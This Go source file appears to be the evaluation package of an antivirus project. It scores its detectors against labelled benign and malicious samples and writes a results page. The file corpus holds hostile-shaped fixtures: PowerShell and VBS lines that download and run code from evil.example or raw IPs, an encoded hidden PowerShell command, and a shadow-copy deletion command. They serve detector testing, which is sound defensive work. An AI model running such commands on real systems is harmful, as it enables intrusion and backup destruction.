// Package eval measures ABA's detectors against labelled corpora: commands
// and files known to be malicious (shapes from public incident reports) or
// benign (real software, admin and developer commands, and look-alikes of
// the malicious shapes). It reports true and false positives, every miss
// and every false alarm, and how long each check takes.
//
// What these numbers are: how the detectors do on this corpus, which the
// project wrote. Not a detection rate against malware in the wild: that needs
// independent testing on real samples in isolated machines, and nothing here
// claims otherwise.
package eval

import (
	"bufio"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/autostart"
	"github.com/vulnix0x4/a-better-antivirus/internal/precursor"
	"github.com/vulnix0x4/a-better-antivirus/internal/scan"
)

// Case is one labelled sample.
type Case struct {
	Bad      bool
	Category string
	Input    string // a command line, or a file name for file cases
}

// Stats are a detector's results on a corpus.
type Stats struct {
	TP, FN, TN, FP int
	Misses         []string            // malicious, not flagged
	FalseAlarms    []string            // benign, flagged
	Weak           int                 // benign with only weak notes (shown as "unusual", not flagged)
	ByCategory     map[string][2]int   // category -> {flagged, total}
	PerCheck       time.Duration       // average time per sample
	Extra          map[string][]string // anything worth listing (by category)
}

// TPR is the share of malicious samples flagged.
func (s Stats) TPR() float64 { return ratio(s.TP, s.TP+s.FN) }

// FPR is the share of benign samples flagged.
func (s Stats) FPR() float64 { return ratio(s.FP, s.FP+s.TN) }

func ratio(a, b int) float64 {
	if b == 0 {
		return 0
	}
	return float64(a) / float64(b)
}

// ReadCases reads a tab-separated corpus: label (bad|good), category, input.
func ReadCases(r io.Reader) ([]Case, error) {
	var out []Case
	sc := bufio.NewScanner(r)
	sc.Buffer(make([]byte, 64<<10), 1<<20)
	for n := 1; sc.Scan(); n++ {
		line := sc.Text()
		if strings.TrimSpace(line) == "" || strings.HasPrefix(line, "#") {
			continue
		}
		f := strings.SplitN(line, "\t", 3)
		if len(f) != 3 || (f[0] != "bad" && f[0] != "good") {
			return nil, fmt.Errorf("line %d: want label<TAB>category<TAB>input", n)
		}
		out = append(out, Case{Bad: f[0] == "bad", Category: f[1], Input: f[2]})
	}
	return out, sc.Err()
}

// CommandFlag is the command-line detector as ABA uses it: a strong
// indicator (shown as "worth a look", used in reports) or a precursor (which
// the backup guard acts on). Weak indicators don't count as flagged.
func CommandFlag(cmd string) (flagged, weak bool, why string) {
	if m := precursor.Check(cmd); m != nil {
		return true, false, "precursor: " + m.Rule
	}
	in := autostart.Indicators(cmd)
	for _, i := range in {
		if i.Strong {
			return true, false, i.ID
		}
	}
	return false, len(in) > 0, ""
}

// Commands runs the command corpus.
func Commands(cases []Case) Stats {
	s := Stats{ByCategory: map[string][2]int{}}
	start := time.Now()
	for _, c := range cases {
		flagged, weak, _ := CommandFlag(c.Input)
		bc := s.ByCategory[label(c)]
		bc[1]++
		if flagged {
			bc[0]++
		}
		s.ByCategory[label(c)] = bc
		switch {
		case c.Bad && flagged:
			s.TP++
		case c.Bad:
			s.FN++
			s.Misses = append(s.Misses, c.Category+": "+c.Input)
		case flagged:
			s.FP++
			s.FalseAlarms = append(s.FalseAlarms, c.Category+": "+c.Input)
		default:
			s.TN++
			if weak {
				s.Weak++
			}
		}
	}
	if len(cases) > 0 {
		s.PerCheck = time.Since(start) / time.Duration(len(cases))
	}
	return s
}

func label(c Case) string {
	if c.Bad {
		return "malicious/" + c.Category
	}
	return "benign/" + c.Category
}

// FileCase is a file to create and scan.
type FileCase struct {
	Bad      bool
	Category string
	Name     string
	Content  string
}

// Files is the file corpus: written to a temporary folder and scanned with
// ABA's scanner (no intelligence: this measures what the analysis alone sees).
var Files = []FileCase{
	{true, "script", "update.ps1", "$u='https://evil.example/p.ps1'\niwr $u -UseBasicParsing | iex\n"},
	{true, "script", "install.ps1", "IEX (New-Object Net.WebClient).DownloadString('http://185.199.1.7/a')\n"},
	{true, "script", "loader.vbs", "Set x = CreateObject(\"MSXML2.XMLHTTP\")\nx.Open \"GET\", \"http://1.2.3.4/a.exe\", False\nx.Send\nSet s = CreateObject(\"ADODB.Stream\")\ns.SaveToFile \"a.exe\", 2\n"},
	{true, "script", "invoice.js", "eval(String.fromCharCode(" + strings.Repeat("119,", 25) + "115))"},
	{true, "script", "run.cmd", "@echo off\npowershell -w hidden -enc SQBFAFgAIAAoAGkAdwByACAAaAB0AHQAcABzADoALwAvAHgALgBlAHgAYQBtAHAAbABlAC8AYQApAA==\n"},
	{true, "script", "fix.bat", "@echo off\nvssadmin delete shadows /all /quiet\n"},
	{true, "disguise", "invoice.pdf.exe", "MZ\x90\x00 pretend program"},
	{true, "disguise", "holiday_photo.jpg", "MZ\x90\x00 pretend program"},
	{true, "disguise", "report\u202efdp.exe", "MZ\x90\x00 pretend program"},
	{false, "script", "backup.bat", "@echo off\nrobocopy C:\\Users\\me\\Documents E:\\Backup /MIR\n"},
	{false, "script", "cleanup.ps1", "Get-ChildItem $env:TEMP -Recurse | Where-Object { $_.LastWriteTime -lt (Get-Date).AddDays(-7) } | Remove-Item -Force\n"},
	{false, "script", "setup-dev.ps1", "winget install Git.Git\nInvoke-WebRequest https://go.dev/dl/go.zip -OutFile go.zip\nExpand-Archive go.zip\n"},
	{false, "script", "menu.js", "document.querySelectorAll('a').forEach(a => a.addEventListener('click', go));\n"},
	{false, "script", "login.vbs", "Set net = CreateObject(\"WScript.Network\")\nnet.MapNetworkDrive \"Z:\", \"\\\\server\\share\"\n"},
	{false, "document", "notes.txt", "shopping list"},
	{false, "document", "report.pdf", "%PDF-1.7 pretend"},
	{false, "program", "setup.tmp", "MZ\x90\x00 an installer's temporary file"},
}

// FilesEval scans the file corpus.
func FilesEval(dir string) (Stats, error) {
	s := Stats{ByCategory: map[string][2]int{}}
	var took time.Duration
	for _, f := range Files {
		p := filepath.Join(dir, f.Name)
		if err := os.WriteFile(p, []byte(f.Content), 0o600); err != nil {
			return s, err
		}
		t := time.Now()
		r := scan.File(p, scan.Options{})
		took += time.Since(t)
		flagged := r.Verdict == scan.Malicious || r.Verdict == scan.Suspicious
		c := Case{Bad: f.Bad, Category: f.Category}
		bc := s.ByCategory[label(c)]
		bc[1]++
		if flagged {
			bc[0]++
		}
		s.ByCategory[label(c)] = bc
		switch {
		case f.Bad && flagged:
			s.TP++
		case f.Bad:
			s.FN++
			s.Misses = append(s.Misses, f.Category+": "+f.Name)
		case flagged:
			s.FP++
			s.FalseAlarms = append(s.FalseAlarms, f.Category+": "+f.Name+" ("+r.Verdict+")")
		default:
			s.TN++
		}
	}
	s.PerCheck = took / time.Duration(len(Files))
	return s, nil
}

// Markdown renders a results page.
func Markdown(version string, at time.Time, cmd, files Stats) string {
	var b strings.Builder
	fmt.Fprintf(&b, "# ABA detector evaluation\n\nABA %s, %s. Generated by `go run ./scripts/eval`.\n\n", version, at.Format("2006-01-02 15:04 MST"))
	b.WriteString("These are results on ABA's own labelled corpus (`internal/eval/corpus`, `internal/eval.Files`): " +
		"malicious shapes from public incident reports and benign real-world commands and files, including look-alikes. " +
		"They show what the detectors catch and where they're wrong on that corpus. They are **not** a detection rate " +
		"against malware in the wild, and don't compare ABA with any antivirus product.\n\n")
	section := func(title string, s Stats) {
		fmt.Fprintf(&b, "## %s\n\n| | count |\n|---|---|\n| malicious flagged (true positives) | %d of %d (%.0f%%) |\n| benign flagged (false positives) | %d of %d (%.0f%%) |\n",
			title, s.TP, s.TP+s.FN, 100*s.TPR(), s.FP, s.FP+s.TN, 100*s.FPR())
		if s.Weak > 0 {
			fmt.Fprintf(&b, "| benign with a weak note only (shown as \"unusual\", not flagged) | %d |\n", s.Weak)
		}
		fmt.Fprintf(&b, "| average time per check | %s |\n\n", s.PerCheck.Round(100*time.Nanosecond))
		var cats []string
		for c := range s.ByCategory {
			cats = append(cats, c)
		}
		sort.Strings(cats)
		b.WriteString("| category | flagged |\n|---|---|\n")
		for _, c := range cats {
			fmt.Fprintf(&b, "| %s | %d of %d |\n", c, s.ByCategory[c][0], s.ByCategory[c][1])
		}
		b.WriteString("\n")
		list := func(name string, xs []string) {
			fmt.Fprintf(&b, "**%s:** ", name)
			if len(xs) == 0 {
				b.WriteString("none.\n\n")
				return
			}
			b.WriteString("\n\n")
			for _, x := range xs {
				fmt.Fprintf(&b, "- `%s`\n", strings.ReplaceAll(x, "`", "'"))
			}
			b.WriteString("\n")
		}
		list("Missed", s.Misses)
		list("False alarms", s.FalseAlarms)
	}
	section("Command lines (startup entries, process command lines)", cmd)
	section("Files (on-demand scan, analysis only, no fingerprints)", files)
	b.WriteString("## Not measured here\n\nLive detection on Windows (baits, instant freeze, the backup guard's response, " +
		"persistence after a catch), latency and resource use need a Windows machine: `scripts/eval/run-windows.ps1` " +
		"measures those in a VM. Until it has been run and its results added here, no number for them is claimed.\n")
	return b.String()
}
